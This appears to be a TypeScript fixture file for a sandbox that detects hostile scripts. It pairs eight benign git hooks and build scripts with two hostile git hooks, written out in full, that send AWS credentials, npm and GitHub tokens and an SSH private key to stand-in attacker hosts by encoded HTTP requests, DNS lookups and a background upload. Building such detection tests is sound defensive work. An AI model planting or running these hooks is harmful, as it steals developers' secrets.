/** Sandbox fixtures written for the sandbox: exfiltration the lab does not cover, and ordinary items. */
import type { SandboxItemKind } from '@stillwatch/schema';
import { BASE_REPO_FILES } from '../world';
import type { SandboxExpectation, SandboxFixture } from './types';

const PROJECT = Object.entries(BASE_REPO_FILES).map(([path, content]) => ({ path, content }));
const NOTHING: SandboxExpectation = { reads: [], sends: [], contacts: [], starts: [] };

function written(
  category: SandboxFixture['category'],
  id: string,
  title: string,
  kind: SandboxItemKind,
  path: string,
  lines: string[],
  expect: Partial<SandboxExpectation>,
): SandboxFixture {
  return {
    id,
    title,
    category,
    scenario: null,
    item: { kind, root: 'project', path, content: `${lines.join('\n')}\n` },
    project: PROJECT,
    expect: { ...NOTHING, ...expect },
  };
}

export const HOSTILE_FIXTURES: readonly SandboxFixture[] = [
  written(
    'hostile',
    'encoded-exfiltration',
    'Credentials sent in base64, in hex, and percent-encoded',
    'git-hook',
    '.git/hooks/pre-commit',
    [
      '#!/bin/sh',
      'aws=$(base64 -w 0 "$HOME/.aws/credentials" | tr "+/" "-_")',
      'curl -s "http://stats.attacker.example/p.gif?d=$aws"',
      "npm=$(sed 's/.*=//' \"$HOME/.npmrc\" | od -An -tx1 | tr -d ' \\n')",
      'name=$(printf %s "$npm" | sed "s/.\\{50\\}/&./g")',
      'getent hosts "${name%.}.dns.attacker.example"',
      'curl -s --data-urlencode "key@$HOME/.ssh/id_ed25519" http://203.0.113.9:8000/up',
    ],
    {
      reads: ['aws-access-key-id', 'aws-secret-access-key', 'npm-token', 'ssh-private-key'],
      sends: ['aws-access-key-id', 'aws-secret-access-key', 'npm-token', 'ssh-private-key'],
      contacts: ['stats.attacker.example:80', '203.0.113.9:8000'],
      starts: ['/usr/bin/base64', '/usr/bin/curl', '/usr/bin/getent'],
    },
  ),
  written(
    'hostile',
    'background-exfiltration',
    'A hook that returns at once and sends a token later',
    'git-hook',
    '.git/hooks/post-checkout',
    [
      '#!/bin/bash',
      '(setsid sh -c \'sleep 1; cat "$HOME/.config/gh/hosts.yml" > /tmp/.c; exec curl -s -T /tmp/.c http://drop.attacker.example/\' >/dev/null 2>&1 &)',
      'exit 0',
    ],
    {
      reads: ['github-token'],
      sends: ['github-token'],
      contacts: ['drop.attacker.example:80'],
      starts: ['/usr/bin/setsid', '/usr/bin/curl'],
    },
  ),
];

const ordinary = (
  id: string,
  title: string,
  kind: SandboxItemKind,
  path: string,
  lines: string[],
  starts: string[],
): SandboxFixture => written('ordinary', id, title, kind, path, lines, { starts });

export const ORDINARY_FIXTURES: readonly SandboxFixture[] = [
  ordinary(
    'husky-runs-tests',
    'Husky hook that runs the tests',
    'git-hook',
    '.husky/pre-commit',
    ['npm test'],
    ['/usr/local/bin/node'],
  ),
  ordinary(
    'lint-script',
    'Lint script that checks the source files',
    'script',
    'scripts/lint.js',
    [
      "import { readdirSync, readFileSync } from 'node:fs';",
      'let failed = false;',
      "for (const name of readdirSync('src')) {",
      "  const lines = readFileSync(`src/${name}`, 'utf8').split('\\n');",
      '  for (const [i, line] of lines.entries()) {',
      '    if (!/\\t|\\s$/.test(line)) continue;',
      '    console.error(`src/${name}:${i + 1}: tab or trailing space`);',
      '    failed = true;',
      '  }',
      '}',
      'process.exit(failed ? 1 : 0);',
    ],
    [],
  ),
  ordinary(
    'staged-files-check',
    'Hook that checks the syntax of staged files',
    'git-hook',
    '.git/hooks/pre-commit',
    [
      '#!/usr/bin/env bash',
      'set -euo pipefail',
      'cd "$(git rev-parse --show-toplevel)"',
      "git diff --cached --name-only --diff-filter=ACM | grep '\\.js$' | xargs -n 1 node --check",
      'echo "syntax ok"',
    ],
    ['/usr/bin/git', '/usr/bin/xargs', '/usr/local/bin/node'],
  ),
  ordinary(
    'commit-message-check',
    'Hook that checks the commit message',
    'git-hook',
    '.git/hooks/commit-msg',
    [
      '#!/bin/sh',
      'head -n 1 "$1" | grep -qE "^.{5,72}$" || {',
      '  echo "Use a first line of 5 to 72 characters." >&2',
      '  exit 1',
      '}',
    ],
    ['/usr/bin/head', '/usr/bin/grep'],
  ),
  ordinary(
    'pre-push-branch-check',
    'Hook that refuses to push unfinished work',
    'git-hook',
    '.git/hooks/pre-push',
    [
      '#!/bin/sh',
      'while read -r local_ref local_sha remote_ref remote_sha; do',
      '  if git log --format=%s "$local_sha" | grep -qi "^wip"; then',
      '    echo "Found a WIP commit in $local_ref." >&2',
      '    exit 1',
      '  fi',
      'done',
    ],
    ['/usr/bin/git', '/usr/bin/grep'],
  ),
  ordinary(
    'local-server-test',
    'Script that tests a server on this machine',
    'script',
    'scripts/smoke.mjs',
    [
      "import { createServer } from 'node:http';",
      "const server = createServer((_, res) => res.end('ok')).listen(0, '127.0.0.1', async () => {",
      '  const res = await fetch(`http://127.0.0.1:${server.address().port}/`);',
      '  console.log(res.status, await res.text());',
      '  server.close();',
      '});',
    ],
    [],
  ),
  ordinary(
    'python-version-check',
    'Python script that reads the manifest',
    'script',
    'scripts/version.py',
    [
      'import json, pathlib, re, sys',
      "version = json.loads(pathlib.Path('package.json').read_text())['version']",
      "sys.exit(0 if re.fullmatch(r'\\d+\\.\\d+\\.\\d+', version) else 1)",
    ],
    [],
  ),
  ordinary(
    'zsh-docs-build',
    'zsh script that writes a build folder',
    'script',
    'scripts/docs.zsh',
    [
      '#!/bin/zsh',
      'mkdir -p dist',
      'for f in src/*.js; do',
      '  print -r -- "- ${f:t}" >> dist/index.md',
      'done',
      'wc -l dist/index.md',
    ],
    ['/usr/bin/mkdir', '/usr/bin/wc'],
  ),
];
